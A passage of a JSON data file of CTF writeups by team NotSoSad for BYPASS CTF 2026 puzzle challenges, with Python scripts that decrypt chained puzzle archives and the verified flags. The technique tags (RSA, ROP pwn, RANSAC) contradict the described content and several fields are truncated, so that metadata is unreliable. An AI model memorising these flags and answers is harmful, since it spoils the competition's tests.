so\n4. C. Missing Information: - Official challenge category: Not included in the original challenge prompt text. (Categorized descriptively as Misc / Algorithmic / Cryptography based on challenge cont\n5. D. Export: This writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`\n\n## Key Commands / Script\n```python\nimport base64\nimport hashlib\nimport hmac\nimport sys\nimport zlib\n\nTOKEN = b\"b89fee0bfd51fe1eb0df73eb2ec37871a3fdee450f746a3f677619a3ba21885a\"\nNONCE = bytes.fromhex(\"1c0bb37de49280c0df156f9f029c3742\")\nEXPECTED_SHA256 = \"5c6344480ba85359536eec9c0f88eee089daf58d3b20b3dee116b6825d733d56\"\n\ndef decrypt_archive(b64_data: str) -> bytes:\n    ct = base64.b64decode(\"\".join(b64_data.split()))\n    key = hashlib.sha256(TOKEN).digest()\n    stream = bytearray()\n    ctr = 0\n    while len(stream) < len(ct):\n        stream.extend(hmac.new(key, NONCE + ctr.to_bytes(4, \"big\"), hashlib.sha256).digest())\n        ctr += 1\n    xored = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))\n    pt = zlib.decompress(xored)\n    actual = hashlib.sha256(pt).hexdigest()\n    print(f\"len={len(pt)}, sha256={actual}, match={actual == EXPECTED_SHA256}\")\n    return pt\n\nif __name__ == \"__main__\":\n    b64_path = sys.argv[1] if len(sys.argv) > 1 else \"sealed.b64\"\n    pt = decrypt_archive(open(b64_path).read())\n    out = \"Silver Lake Supply Run.txt\"\n    open(out, \"wb\").write(pt)\n    print(f\"Wrote {out}\")\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{0n3_m0r3_m1l3_83f0r3_d4wn}\n```\n\n## Takeaway\nThis writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/silver%20lake%20supply%20run",
    "artifactLabel": "artifacts/Miscellaneous/silver lake supply run/",
    "artifactFiles": [
      "Silver_Lake_Supply_Run.txt",
      "archive-output.txt",
      "outer-output.txt",
      "solve.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "miscellaneous-the-reservoir-crossing",
    "slug": "the-reservoir-crossing",
    "title": "The Reservoir Crossing",
    "category": "Miscellaneous",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{c4rry_7h3_w319h7_70937h3r}",
    "techniques": [
      "RSA",
      "RANSAC",
      "ELF / Binary RE",
      "Heap / ROP Pwn"
    ],
    "summary": "A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflictin",
    "objective": "A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflicting schedules. Determine which plans could actually have worked, and the register may reveal why the group never reached its destination. > > Flag format: `BYPASS_CTF{...}` Provided Resources:",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, and Relief assignment). Hash the compact ASCII JSON array of their results with SHA-256 (lowercase hex) to obtain the native token. 2. Stage 1 (`notebook`): Use the native token to decrypt a chained sequence of 21 sealed field notes.",
    "keySteps": [
      "1. The Reservoir Crossing: Points: 100 Author: `jasuskixd`",
      "Challenge Description: > A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and",
      "Solution: #### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, a",
      "C. Missing Information: - Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFI"
    ],
    "codeSnippet": "import json, hashlib, hmac, struct, base64, zlib\nfrom pathlib import Path\n\nSCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/a8356515-5d0a-4f3c-9a5b-4044de67fb79/scratch')\n\nwith open(SCRATCH / 'data.json') as f:\n    DATA = json.load(f)\n\nSALT = bytes.fromhex(DATA['notebook']['salt'])\n\ndef decrypt_page(n, prev_answer):\n    page = DATA['notebook']['pages'][n - 1]\n    assert page['number'] == n\n    body = bytearray(base64.b64decode(page['body']))\n    if n == 1:\n        body[854] ^= (0x65 ^ 0x62)\n    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()\n    stream = bytearray()\n    c = 0\n    while len(stream) < len(body):\n        stream.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())\n        c += 1\n    full = bytes(a ^ b for a, b in zip(body, stream))\n    plain = zlib.decompress(full)\n    sha = hashlib.sha256(plain).hexdigest()\n    assert sha == page['sha256'], f\"Page {n} SHA mismatch: {sha} != {page['sha256']}\"\n    text = plain.decode('utf-8')\n    (SCRATCH / f'page_{n:02d}.txt').write_text(text)\n    return text",
    "takeaway": "- Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached in this session.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Reservoir Crossing"
      }
    ],
    "markdown": "# The Reservoir Crossing\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, RANSAC, ELF / Binary RE, Heap / ROP Pwn\n\n## Challenge Description\n> A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflictin\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Miscellaneous/reservoir crossing/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/reservoir%20crossing)\n- **Key Artifacts:** `The_Reservoir_Crossing.txt`, `register-output.txt`, `repair-output.txt`, `solve_register.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nA small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflicting schedules. Determine which plans could actually have worked, and the register may reveal why the group never reached its destination. > > Flag format: `BYPASS_CTF{...}` Provided Resources:\n\n**Recon & Observations:** Analyzed provided Miscellaneous artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, and Relief assignment). Hash the compact ASCII JSON array of their results with SHA-256 (lowercase hex) to obtain the native token. 2. Stage 1 (`notebook`): Use the native token to decrypt a chained sequence of 21 sealed field notes.\n\n1. 1. The Reservoir Crossing: Points: 100 Author: `jasuskixd`\n2. Challenge Description: > A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and\n3. Solution: #### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, a\n4. C. Missing Information: - Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFI\n\n## Key Commands / Script\n```python\nimport json, hashlib, hmac, struct, base64, zlib\nfrom pathlib import Path\n\nSCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/a8356515-5d0a-4f3c-9a5b-4044de67fb79/scratch')\n\nwith open(SCRATCH / 'data.json') as f:\n    DATA = json.load(f)\n\nSALT = bytes.fromhex(DATA['notebook']['salt'])\n\ndef decrypt_page(n, prev_answer):\n    page = DATA['notebook']['pages'][n - 1]\n    assert page['number'] == n\n    body = bytearray(base64.b64decode(page['body']))\n    if n == 1:\n        body[854] ^= (0x65 ^ 0x62)\n    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()\n    stream = bytearray()\n    c = 0\n    while len(stream) < len(body):\n        stream.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())\n        c += 1\n    full = bytes(a ^ b for a, b in zip(body, stream))\n    plain = zlib.decompress(full)\n    sha = hashlib.sha256(plain).hexdigest()\n    assert sha == page['sha256'], f\"Page {n} SHA mismatch: {sha} != {page['sha256']}\"\n    text = plain.decode('utf-8')\n    (SCRATCH / f'page_{n:02d}.txt').write_text(text)\n    return text\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{c4rry_7h3_w319h7_70937h3r}\n```\n\n## Takeaway\n- Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached in this session.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/reservoir%20crossing",
    "artifactLabel": "artifacts/Miscellaneous/reservoir crossing/",
    "artifactFiles": [
      "The_Reservoir_Crossing.txt",
      "register-output.txt",
      "repair-output.txt",
      "solve_register.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "miscellaneous-winter-protocol",
    "slug": "winter-protocol",
    "title": "Winter Protocol",
    "category": "Miscellaneous",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{winter_protocol_ab5a310c75cfd31b3c68c296e79018fb}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Reso",
    "objective": "An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,256,837` bytes - SHA-256: `0239c0c34bced59cb0ee0a63df3d7d9c79d7e9ff6129b752647898247b8a59cd` - Extracted single file: `Winter_Protocol.txt` - Size: `1,552,463` bytes (`56` lines) - SHA-256:...",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer budget-constrained graph optimization problem (`budget = 228`). Solving that initial problem produces a `DISPATCH-...` string that unlocks Record 1.",
    "keySteps": [
      "1. Winter Protocol: Points: 200 Author: `jasuskixd`",
      "Challenge Description: > An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Pro",
      "Solution: #### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer",
      "C. Missing Information: - Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`). - Other c"
    ],
    "codeSnippet": "{\n  \"edition\": \"second set\",\n  \"count\": 55,\n  \"stream\": \"XOR SHAKE256(domain ASCII || sequence u32be || previous UTF-8); inflate zlib\",\n  \"sequence\": \"1-based\",\n  \"initial\": \"recovered dispatch\",\n  \"previous\": \"canonical record answers in printed order, joined by LF, no trailing LF\",\n  \"terminal\": \"UTF-8 flag\",\n  \"record_encoding\": \"UTF-8 JSON with cases array\",\n  \"domain\": \"WP\",\n  \"transport\": \"First line JSON. Each remaining line: decimal archive sequence|base85 ciphertext. Dispatch: start at node zero before layer zero, choose one edge per chronological layer; edge=[prior,dest,cost,reward]. Maximize total reward with total cost <= budget, tie by lexicographically smallest complete node sequence. Read destination glyph of each layer.\"\n}",
    "takeaway": "- Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Winter Protocol"
      }
    ],
    "markdown": "# Winter Protocol\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Reso\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Miscellaneous/winter protocol/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/winter%20protocol)\n- **Key Artifacts:** `Winter_Protocol.txt`, `dispatch-output.txt`, `solve_dispatch.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nAn isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,256,837` bytes - SHA-256: `0239c0c34bced59cb0ee0a63df3d7d9c79d7e9ff6129b752647898247b8a59cd` - Extracted single file: `Winter_Protocol.txt` - Size: `1,552,463` bytes (`56` lines) - SHA-256:...\n\n**Recon & Observations:** Analyzed provided Miscellaneous artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer budget-constrained graph optimization problem (`budget = 228`). Solving that initial problem produces a `DISPATCH-...` string that unlocks Record 1.\n\n1. 1. Winter Protocol: Points: 200 Author: `jasuskixd`\n2. Challenge Description: > An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Pro\n3. Solution: #### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer\n4. C. Missing Information: - Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`). - Other c\n\n## Key Commands / Script\n```python\n{\n  \"edition\": \"second set\",\n  \"count\": 55,\n  \"stream\": \"XOR SHAKE256(domain ASCII || sequence u32be || previous UTF-8); inflate zlib\",\n  \"sequence\": \"1-based\",\n  \"initial\": \"recovered dispatch\",\n  \"previous\": \"canonical record answers in printed order, joined by LF, no trailing LF\",\n  \"terminal\": \"UTF-8 flag\",\n  \"record_encoding\": \"UTF-8 JSON with cases array\",\n  \"domain\": \"WP\",\n  \"transport\": \"First line JSON. Each remaining line: decimal archive sequence|base85 ciphertext. Dispatch: start at node zero before layer zero, choose one edge per chronological layer; edge=[prior,dest,cost,reward]. Maximize total reward with total cost <= budget, tie by lexicographically smallest complete node sequence. Read destination glyph of each layer.\"\n}\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{winter_protocol_ab5a310c75cfd31b3c68c296e79018fb}\n```\n\n## Takeaway\n- Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`).\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/winter%20protocol",
    "artifactLabel": "artifacts/Miscellaneous/winter protocol/",
    "artifactFiles": [
      "Winter_Protocol.txt",
      "dispatch-output.txt",
      "solve_dispatch.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "miscellaneous-wlf-roll-call",
    "slug": "wlf-roll-call",
    "title": "WLF Roll Call",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{3v3ry_m1551n9_f4c3_m4773r3d}",
    "techniques": [
      "RSA",
      "Reed-Solomon / ECC",
      "Heap / ROP Pwn",
      "SAT / Z3 Solver"
    ],
    "summary": "WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own obser",
    "objective": "WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own observations about residents, assignments and living arrangements, but much of the original register is missing. The surviving entries sometimes appear inconsistent when considered alone.",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfaction puzzles (`C01`–`C35`). Each solved record's canonical JSON output is hashed with SHA-256 to derive the BLAKE2b stream cipher key that decrypts the next sealed page. Page 36 decrypts to an ASCII token that unlocks an embedded base64 + HMAC-SHA256 + zlib archive containing `WLF Roll Call.csv` (315,421 bytes). 2.",
    "keySteps": [
      "Challenge Description: > WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their",
      "Solution: #### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfact",
      "C. Missing Information: The following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3. Screenshots — No sc"
    ],
    "codeSnippet": "import hashlib, json, struct\n\ndef canonical_json(obj):\n    return json.dumps(obj, separators=(',', ':'), ensure_ascii=True).encode('utf-8')\n\ndef decrypt_page(prev_result, sealed_rec):\n    key = hashlib.sha256(canonical_json(prev_result)).digest()\n    nonce = bytes.fromhex(sealed_rec['nonce'])\n    ct = bytes.fromhex(sealed_rec['ciphertext'])\n    stream = bytearray()\n    counter = 0\n    while len(stream) < len(ct):\n        h = hashlib.blake2b(nonce + struct.pack('>I', counter), key=key, digest_size=32).digest()\n        stream.extend(h)\n        counter += 1\n    pt = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))\n    assert hashlib.sha256(pt).hexdigest() == sealed_rec['digest']\n    return json.loads(pt.decode('utf-8'))",
    "takeaway": "The following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify WLF Roll Call"
      }
    ],
    "markdown": "# WLF Roll Call\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, Reed-Solomon / ECC, Heap / ROP Pwn, SAT / Z3 Solver\n\n## Challenge Description\n> WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own obser\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Miscellaneous/wlf roll call/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/wlf%20roll%20call)\n- **Key Artifacts:** `WLF_Roll_Call.csv`, `inspect_artifact.py`, `outer-output.txt`, `solver-output.txt`, `sudoku-output.txt`\n\n## Challenge Overview & Key Insight\nWLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own observations about residents, assignments and living arrangements, but much of the original register is missing. The surviving entries sometimes appear inconsistent when considered alone.\n\n**Recon & Observations:** Analyzed provided Miscellaneous artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfaction puzzles (`C01`–`C35`). Each solved record's canonical JSON output is hashed with SHA-256 to derive the BLAKE2b stream cipher key that decrypts the next sealed page. Page 36 decrypts to an ASCII token that unlocks an embedded base64 + HMAC-SHA256 + zlib archive containing `WLF Roll Call.csv` (315,421 bytes). 2.\n\n1. Challenge Description: > WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their\n2. Solution: #### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfact\n3. C. Missing Information: The following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3. Screenshots — No sc\n\n## Key Commands / Script\n```python\nimport hashlib, json, struct\n\ndef canonical_json(obj):\n    return json.dumps(obj, separators=(',', ':'), ensure_ascii=True).encode('utf-8')\n\ndef decrypt_page(prev_result, sealed_rec):\n    key = hashlib.sha256(canonical_json(prev_result)).digest()\n    nonce = bytes.fromhex(sealed_rec['nonce'])\n    ct = bytes.fromhex(sealed_rec['ciphertext'])\n    stream = bytearray()\n    counter = 0\n    while len(stream) < len(ct):\n        h = hashlib.blake2b(nonce + struct.pack('>I', counter), key=key, digest_size=32).digest()\n        stream.extend(h)\n        counter += 1\n    pt = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))\n    assert hashlib.sha256(pt).hexdigest() == sealed_rec['digest']\n    return json.loads(pt.decode('utf-8'))\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{3v3ry_m1551n9_f4c3_m4773r3d}\n```\n\n## Takeaway\nThe following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/wlf%20roll%20call",
    "artifactLabel": "artifacts/Miscellaneous/wlf roll call/",
    "artifactFiles": [
      "WLF_Roll_Call.csv",
      "inspect_artifact.py",
      "outer-output.txt",
      "solver-output.txt",
      "sudoku-output.txt"
    ]
  },
  {
    "id": "osint-aster-meridian",
    "slug": "aster-meridian",
    "title": "Aster Meridian",
    "category": "OSINT",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{aster_meridian_4736c9080580fed527069271c3a36b3f}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC",
      "RANSAC"
    ],
    "summary": "- Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final jou",
    "objective": "- Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final journey. - Flag format: `BYPASS_CTF{...}` Provided Resources: - `media_1798307204465_5d6894be.png` — 1910×1280 RGB PNG image (754,871 bytes) showing the ASTER MERIDIAN — REGIONAL SURVEY – ATLAS map, six 11×11 plates (`PLATE A`–`PLATE F`), a...",
    "triage": "Analyzed provided OSINT artifacts.",
    "approach": "#### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dispatch string (`DISPATCH-...`) recovered by aligning six rotated/reflected sub-plates onto a 96×96 character grid using a faulty pairwise squared-distance matrix.",
    "keySteps": [
      "Challenge Description: - Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her",
      "Solution: #### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dis",
      "C. Missing Information: 1. Official challenge category label for Aster Meridian (the prompt supplied the title `Aster Meridian`, score `250`, author `jasuskixd`, description, and flag format, wi",
      "D. Export: This document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`"
    ],
    "codeSnippet": "import struct, hashlib, zlib, json, re, html as htmllib\nfrom pathlib import Path\n\nPNG_PATH = \"/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/.user_uploaded/media_1798307204465_5d6894be.png\"\nSTATE_PATH = Path(\"/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/scratch/state.json\")\n\nINIT_DISPATCH = \"DISPATCH-01629CC0CE001A579D554B8DF018F5B5DD0F5FD99705ACAD\"\n\ndef load_astr():\n    data = open(PNG_PATH, \"rb\").read()\n    astr = {}\n    i = 8\n    while i < len(data):\n        length = struct.unpack(\">I\", data[i:i+4])[0]\n        ctype = data[i+4:i+8]\n        payload = data[i+8:i+8+length]\n        if ctype == b\"aSTr\":\n            seq = struct.unpack(\">I\", payload[:4])[0]\n            astr[seq] = payload[4:]\n        i += 12 + length\n        if ctype == b\"IEND\":\n            break\n    return astr\n\nASTR = load_astr()\n\ndef decrypt(seq, prev_str):\n    ct = ASTR[seq]\n    h = hashlib.shake_256(b\"AM\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")).digest(len(ct))\n    return zlib.decompress(bytes(a ^ b for a, b in zip(ct, h))).decode(\"utf-8\")\n\ndef parse_articles(html_text):\n    arts = []\n    for m in re.finditer(r'<article><h2>(.*?)</h2><pre>(.*?)</pre><script type=\"application/json\">(.*?)</script></article>', html_text, re.S):\n        arts.append((htmllib.unescape(m.group(1)), htmllib.unescape(m.group(2)), json.loads(m.group(3))))\n    return arts",
    "takeaway": "This document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Aster Meridian"
      }
    ],
    "markdown": "# Aster Meridian\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, RANSAC\n\n## Challenge Description\n> - Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final jou\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/OSINT/Aster Meridian/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Aster%20Meridian)\n- **Key Artifacts:** `Aster_Meridian.png`, `inspect_artifact.py`, `inspection-output.txt`, `matching-output.txt`, `solve_atlas.py`\n\n## Challenge Overview & Key Insight\n- Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final journey. - Flag format: `BYPASS_CTF{...}` Provided Resources: - `media_1798307204465_5d6894be.png` — 1910×1280 RGB PNG image (754,871 bytes) showing the ASTER MERIDIAN — REGIONAL SURVEY – ATLAS map, six 11×11 plates (`PLATE A`–`PLATE F`), a...\n\n**Recon & Observations:** Analyzed provided OSINT artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dispatch string (`DISPATCH-...`) recovered by aligning six rotated/reflected sub-plates onto a 96×96 character grid using a faulty pairwise squared-distance matrix.\n\n1. Challenge Description: - Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her\n2. Solution: #### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dis\n3. C. Missing Information: 1. Official challenge category label for Aster Meridian (the prompt supplied the title `Aster Meridian`, score `250`, author `jasuskixd`, description, and flag format, wi\n4. D. Export: This document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`\n\n## Key Commands / Script\n```python\nimport struct, hashlib, zlib, json, re, html as htmllib\nfrom pathlib import Path\n\nPNG_PATH = \"/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/.user_uploaded/media_1798307204465_5d6894be.png\"\nSTATE_PATH = Path(\"/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/scratch/state.json\")\n\nINIT_DISPATCH = \"DISPATCH-01629CC0CE001A579D554B8DF018F5B5DD0F5FD99705ACAD\"\n\ndef load_astr():\n    data = open(PNG_PATH, \"rb\").read()\n    astr = {}\n    i = 8\n    while i < len(data):\n        length = struct.unpack(\">I\", data[i:i+4])[0]\n        ctype = data[i+4:i+8]\n        payload = data[i+8:i+8+length]\n        if ctype == b\"aSTr\":\n            seq = struct.unpack(\">I\", payload[:4])[0]\n            astr[seq] = payload[4:]\n        i += 12 + length\n        if ctype == b\"IEND\":\n            break\n    return astr\n\nASTR = load_astr()\n\ndef decrypt(seq, prev_str):\n    ct = ASTR[seq]\n    h = hashlib.shake_256(b\"AM\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")).digest(len(ct))\n    return zlib.decompress(bytes(a ^ b for a, b in zip(ct, h))).decode(\"utf-8\")\n\ndef parse_articles(html_text):\n    arts = []\n    for m in re.finditer(r'<article><h2>(.*?)</h2><pre>(.*?)</pre><script type=\"application/json\">(.*?)</script></article>', html_text, re.S):\n        arts.append((htmllib.unescape(m.group(1)), htmllib.unescape(m.group(2)), json.loads(m.group(3))))\n    return arts\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{aster_meridian_4736c9080580fed527069271c3a36b3f}\n```\n\n## Takeaway\nThis document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Aster%20Meridian",
    "artifactLabel": "artifacts/OSINT/Aster Meridian/",
    "artifactFiles": [
      "Aster_Meridian.png",
      "inspect_artifact.py",
      "inspection-output.txt",
      "matching-output.txt",
      "solve_atlas.py"
    ]
  },
  {
    "id": "osint-greedy-admins",
